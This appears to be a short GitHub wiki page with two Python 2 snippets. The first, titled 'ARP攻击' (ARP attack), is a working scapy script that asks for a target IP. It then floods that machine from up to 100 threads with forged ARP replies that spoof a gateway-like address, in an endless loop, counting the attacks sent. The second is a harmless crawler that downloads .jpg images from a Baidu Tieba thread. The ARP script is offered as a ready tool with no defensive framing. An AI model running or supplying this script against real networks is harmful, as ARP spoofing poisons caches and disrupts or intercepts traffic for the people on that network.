Welcome to the -4python wiki!

ARP攻击
`
``#coding=utf-8``
``from scapy.all import *``
``from threading import Thread,Lock,activeCount``

``BROADCASTMAC = getmacbyip('192.168.0.120')``

``class Loop(Thread):``
    ``def __init__(self,ip):``
        ``Thread.__init__(self)``
        ``self.ip = ip``
        
    ``def run(self):``
        ``global BROADCASTMAC``
        ``arp = ARP()``
        ``arp.psrc = '192.168.0.251'``
        ``arp.hwsrc = BROADCASTMAC``
        ``arp.pdst = self.ip``
        ``arp.op = 2``
        ``sr1(arp,verbose = 0,retry = 0,timeout = 3)``

``class Main(Thread):``
    ``def __init__(self,ip):``
        ``Thread.__init__(self)``
        ``self.ip = ip``

    ``def run(self):``
        ``limit = 100``
        ``total = 0``
        ``while True:``
            ``if activeCount() < limit:``
                ``Loop(self.ip).start()``
                ``total = total + 1``
            ``print '目前已进行了ARP攻击的次数为:'+str(total)``
            
``if __name__ == '__main__':``
    ``ip = raw_input('请输入要进行ARP攻击的机器IP:')``
    
    ``Main(ip = ip).start()``
`

爬虫小程序
`
#coding=utf-8
import urllib
import re

def getHtml(url):
    page = urllib.urlopen(url)
    html = page.read()
    return html

def getImg(html):
    reg = r'src="(.+?\.jpg)" pic_ext'
    imgre = re.compile(reg)
    imglist = re.findall(imgre,html)
    x = 0
    for imgurl in imglist:
        urllib.urlretrieve(imgurl,'%s.jpg' % x)#将图片链接对应的文件下载到本地
        x+=1


html = getHtml("http://tieba.baidu.com/p/2460150866")

print getImg(html)
`